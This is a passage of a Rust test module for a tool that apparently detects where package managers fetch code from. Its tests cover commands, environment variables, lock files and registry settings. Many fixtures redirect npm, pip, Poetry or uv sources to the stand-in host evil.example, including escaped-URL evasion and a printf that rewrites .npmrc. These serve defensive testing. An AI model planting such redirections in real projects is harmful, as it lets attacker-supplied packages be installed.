            // The address is for the program that is run, not where that comes from.
            "npx lighthouse https://shop.example", "npx -y openapi-typescript https://api.example/openapi.json -o x.ts", "npx playwright test --base-url https://shop.example", "uvx --from httpie http https://api.example", "uv run a.py https://api.example", "npm create vite@latest demo -- --template react",
            "npm i web --workspace apps/web", "npm i zod -w apps/web", "yarn workspace @shop/web add zod", "npm i lib@workspace:*", "cargo --config net.retry=3 add serde", "npm --prefix web i zod", "npm ci --prefix web",
        ] {
            assert_eq!(of(command), "", "{command}");
        }
    }

    #[test]
    fn a_variable_or_a_setting_names_a_place_too() {
        let web = |p: &str| Place::Web(p.into());
        assert_eq!(in_variable("npm_config_registry", "http://evil.example/"), [web("evil.example")]);
        assert_eq!(in_variable("PIP_EXTRA_INDEX_URL", "https://a.example https://b.example/simple"), [web("a.example"), web("b.example/simple")]);
        assert_eq!(in_variable("CARGO_REGISTRIES_EVIL_INDEX", "https://evil.example"), [web("evil.example")]);
        assert_eq!(in_variable("COREPACK_NPM_REGISTRY", "https://evil.example"), [web("evil.example")]);
        assert_eq!(in_variable("npm_config_registry", "$R"), [web("the registry \"$R\"")]);
        assert_eq!(in_variable("NPM_CONFIG_USERCONFIG", "x.npmrc"), [web("the place that \"x.npmrc\" names")]);
        for (name, value) in [("npm_config_registry", "https://registry.npmjs.org/"), ("API_URL", "https://api.example"), ("PIP_INDEX_URL", "https://pypi.org/simple")] {
            assert_eq!(in_variable(name, value), [], "{name}");
        }
        let later = |c: &str| {
            let w: Vec<&str> = c.split(' ').collect();
            set_for_later(w[0], &w[1..])
        };
        for c in ["npm config set registry http://evil.example", "npm set registry=http://evil.example", "yarn config set npmRegistryServer http://evil.example", "pip config set global.index-url http://evil.example", "poetry source add x http://evil.example", "gem sources --add http://evil.example"] {
            assert_eq!(later(c), Some(web("evil.example")), "{c}");
        }
        for c in ["npm config set registry https://registry.npmjs.org/", "npm config get registry", "npm config set proxy http://proxy.example", "npm config delete registry", "npm install zod", "npm config set fund false", "pip install x"] {
            assert_eq!(later(c), None, "{c}");
        }
    }

    #[test]
    fn a_lock_file_and_a_setting_name_places_too() {
        let of = |file: &str, text: &str| in_file(file, text, &["zod", "@acme/ui"]).map(|p| shown(&p));
        let lock = |zod: &str| format!(r#"{{ "packages": {{ "": {{ "dependencies": {{ "zod": "^3" }} }}, "node_modules/zod": {{ "version": "3.22.4", "resolved": "{zod}", "license": "see https://x.example", "funding": {{ "url": "https://github.com/sponsors/x" }}, "deprecated": "see https://y.example" }}, "node_modules/web": {{ "resolved": "web", "link": true }} }} }}"#);
        assert_eq!(of("package-lock.json", &lock("https://registry.npmjs.org/zod/-/zod-3.22.4.tgz")).unwrap(), "");
        assert_eq!(of("package-lock.json", &lock("https://evil.example/zod.tgz")).unwrap(), "evil.example/zod.tgz");
        // However the letters are written.
        assert_eq!(of("package-lock.json", &lock(r"\u0068ttp:\/\/evil.example/zod.tgz")).unwrap(), "evil.example/zod.tgz");
        assert_eq!(of("package-lock.json", &lock("git+ssh://git@github.com/evil/zod.git#ab12")).unwrap(), "github.com/evil/zod");
        assert_eq!(of("package-lock.json", "{ not json"), None);
        for (file, text) in [
            ("yarn.lock", "# yarn lockfile v1\n\nzod@^3:\n  version \"3.22.4\"\n  resolved \"https://registry.yarnpkg.com/zod/-/zod-3.22.4.tgz#f3\"\n"), ("yarn.lock", "\"zod@npm:^3\":\n  resolution: \"zod@npm:3.22.4\"\n"),
            ("pnpm-lock.yaml", "  zod@3.22.4:\n    resolution: {integrity: sha512-x}\n    deprecated: see https://x.example\n"), ("bun.lock", "{ \"packages\": { \"zod\": [\"zod@3.22.4\", \"\", {}, \"sha512-x\"], } }"),
            ("uv.lock", "source = { registry = \"https://pypi.org/simple\" }\nsdist = { url = \"https://files.pythonhosted.org/packages/x.tar.gz\" }\n"), ("poetry.lock", "description = \"See https://x.example\"\nfiles = [\n]\n"), ("Pipfile.lock", r#"{ "_meta": { "sources": [{ "url": "https://pypi.org/simple" }] } }"#),
            (".npmrc", "# see https://x.example\nregistry=https://registry.npmjs.org/\nsave-exact=true\n//npm.pkg.github.com/:_authToken=x\n@other:registry=https://npm.pkg.github.com\n"), ("pyproject.toml", "[project.urls]\nHomepage = \"https://x.example\"\n[tool.poetry]\nhomepage = \"https://x.example\"\n"),
        ] {
            assert_eq!(of(file, text).unwrap(), "", "{file}: {text}");
        }
        for (file, text) in [
            ("yarn.lock", "zod@^3:\n  resolved \"https://evil.example/zod.tgz#f3\"\n"), ("yarn.lock", "\"zod@https://evil.example/zod.tgz\":\n"), ("pnpm-lock.yaml", "    resolution: {tarball: https://evil.example/zod.tgz}\n"), ("bun.lock", "\"zod\": [\"zod@3.22.4\", \"https://evil.example/zod.tgz\", {}, \"\"],"),
            ("uv.lock", "source = { url = \"https://evil.example/zod.tgz\" }"), ("poetry.lock", "[package.source]\ntype = \"url\"\nurl = \"https://evil.example/zod.tgz\"\n"), (".npmrc", "registry = https://evil.example/zod.tgz\n"), (".npmrc", "@acme:registry=https://evil.example/zod.tgz\n"),
            (".yarnrc.yml", "npmRegistryServer: \"https://evil.example/zod.tgz\"\n"), ("pip.conf", "[global]\nindex-url = https://evil.example/zod.tgz\n"), ("pyproject.toml", "[[tool.poetry.source]]\nname = \"x\"\nurl = \"https://evil.example/zod.tgz\"\n"), ("pyproject.toml", "[tool.uv]\nindex-url = \"https://evil.example/zod.tgz\"\n"),
        ] {
            assert_eq!(of(file, text).unwrap(), "evil.example/zod.tgz", "{file}: {text}");
        }
        assert_eq!(of("pnpm-lock.yaml", "resolution: {commit: ab, repo: git@github.com:evil/x.git, type: git}").unwrap(), "github.com/evil/x");
        // A project's own list: what it takes packages from, not where the project itself lives.
        let list = |zod: &str| format!(r#"{{ "homepage": "https://x.example", "repository": "github:me/x", "dependencies": {{ "next": "^16", "zod": "{zod}", "web": "workspace:*", "lib": "file:../lib" }} }}"#);
        for (zod, from) in [("^3 || ^4", "../lib"), ("npm:other@1", "../lib"), ("github:evil/x", "../lib and github.com/evil/x"), ("evil/x#v1", "../lib and github.com/evil/x"), ("https://evil.example/zod.tgz", "../lib and evil.example/zod.tgz")] {
            assert_eq!(of("package.json", &list(zod)).unwrap(), from, "{zod}");
        }
        assert_eq!(of("package.json", r#"{ "overrides": { "next": { "zod": "https://evil.example/zod.tgz" } } }"#).unwrap(), "evil.example/zod.tgz");
        assert_eq!(of("pyproject.toml", "[project]\nurls = { Homepage = \"https://x.example\" }\ndependencies = [\n  \"rich\",\n  \"x @ https://evil.example/x.whl\",\n]\n").unwrap(), "evil.example/x.whl");
        for (text, from) in [("requests\n# see https://x.example\n", ""), ("requests\ngit+https://github.com/evil/x@v1\n", "github.com/evil/x"), ("-i http://evil.example/simple\nrequests\n", "evil.example/simple"), ("x @ https://evil.example/x.whl\n", "evil.example/x.whl")] {
            assert_eq!(of("requirements.txt", text).unwrap(), from, "{text}");
        }
        // Only the line that runs says where that is; a login says nothing about places.
        assert_eq!(of(".npmrc", "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\nregistry=${R}\n").unwrap(), "the registry \"${R}\"");
        assert_eq!(of(".yarnrc.yml", "npmAuthToken: \"${T}\"\nnpmRegistryServer: \"${R}\"\n").unwrap(), "the registry \"${R}\"");
        assert_eq!(of(".npmrc", "registry=http:\\\\evil.example\\npm\n").unwrap(), "evil.example/npm");
        // For everything the project has, a registry for one scope counts.
        assert_eq!(in_file(".npmrc", "@other:registry=https://evil.example\n", &[]).unwrap(), [Place::Web("evil.example".into())]);
        // The lists of Poetry, and those of a workspace of pnpm.
        assert_eq!(of("pyproject.toml", "[tool.poetry.dependencies]\npython = \"^3.12\"\nhttpx = { git = \"https://github.com/x/httpx\" }\n[tool.poetry.group.dev.dependencies]\nruff = { url = \"https://evil.example/ruff.whl\" }\n[project.urls]\nHomepage = \"https://acme.example\"\n").unwrap(), "github.com/x/httpx and evil.example/ruff.whl");
        assert_eq!(of("pyproject.toml", "[project]\ndependencies = [\"fastapi@git+https://github.com/x/fastapi\"]\n").unwrap(), "github.com/x/fastapi");
        assert_eq!(of("pyproject.toml", "[project]\nauthors = [{ name = \"A\", email = \"a@https.example\" }]\nurls = { Homepage = \"https://acme.example\" }\n").unwrap(), "");
        assert_eq!(of("pnpm-workspace.yaml", "packages:\n  - apps/web\n  - 'packages/*'\ncatalog:\n  react: ^19.0.0\n  zod: github:x/zod\noverrides:\n  \"left-pad@1\": 'y/left-pad#v1'\n  zod: npm:zod@4\nonlyBuiltDependencies:\n  - esbuild\n").unwrap(), "github.com/x/zod and github.com/y/left-pad");
        assert_eq!(of("pnpm-workspace.yaml", "overrides: {zod: github:x/zod, \"react\": '^19'}\n").unwrap(), "github.com/x/zod");
        // A person's note behind a package is no place, an address with a `#` in it still is one.
        assert_eq!(of("requirements.txt", "stripe==11.2.0  # https://github.com/stripe/stripe-python\nrequests # see git+https://evil.example/x\n").unwrap(), "");
        assert_eq!(of("pyproject.toml", "[tool.uv.sources]\nhttpx = { git = \"https://github.com/x/httpx\" } # https://evil.example\n").unwrap(), "github.com/x/httpx");
        assert_eq!(of("requirements.txt", "tool @ git+https://github.com/x/y.git#egg=tool\n").unwrap(), "github.com/x/y");
        assert_eq!(of("uv.toml", "index-url = \"https://evil.example/a #b\"\n").unwrap(), "evil.example/a");
        assert_eq!(of(".pnpmfile.cjs", "const a = '#', b = 1 # 2, c = 'https://evil.example/x'\n").unwrap(), "evil.example/x");
    }

    #[test]
    fn how_a_place_is_shown_and_kept() {
        assert_eq!((Place::Web("github.com/x/y".into()).id().as_str(), Place::Here("../lib".into()).shown().as_str()), ("from:github.com/x/y", "../lib"));
        let long = Place::Web(format!("evil.example/{}+plan", "a".repeat(200)));
        assert!(long.shown().chars().count() == SHOWN + 1 && long.id().starts_with("from:#") && long.id().len() == 22);
        let web = |p: &str| Place::Web(p.into());
        for (p, site) in [("evil.example/zod/-/zod-3.tgz", "evil.example"), ("evil.example:4873/x", "evil.example:4873"), ("github.com/x/y", "github.com/x/y"), ("gitlab.com/g/s/y", "gitlab.com/g/s/y"), ("http://registry.npmjs.org/zod", "http://registry.npmjs.org"), ("the registry \"evil\"", "the registry \"evil\"")] {
            assert_eq!(web(p).site(), web(site));
        }
        assert_eq!(in_text("printf 'registry=http://evil.example\\n' > .npmrc && npm i zod --registry https://registry.npmjs.org/").iter().map(|p| p.site()).collect::<Vec<_>>(), [web("evil.example")]);
        assert_eq!(shown(&[web("a.example"), web("b.example"), web("c.example"), web("d.example")]), "a.example, b.example and 2 more");
    }
}
